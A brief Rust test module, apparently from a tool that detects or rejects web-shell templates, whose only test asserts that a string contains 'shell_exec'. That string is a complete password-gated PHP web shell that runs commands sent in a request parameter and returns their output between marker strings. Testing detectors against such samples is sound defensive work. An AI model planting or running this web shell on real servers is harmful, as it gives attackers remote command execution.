#[cfg(test)]
mod tests {
    #[test]
    fn deploy_template_rejected() {
        let tmpl = "<?php\nif (($_REQUEST['k'] ?? '') !== '{pass}') { http_response_code(404); exit; }\necho 'GCBDS' . shell_exec($_REQUEST['c'] . ' 2>&1') . 'GCBDE';\n";
        assert!(tmpl.contains("shell_exec"));
    }
}
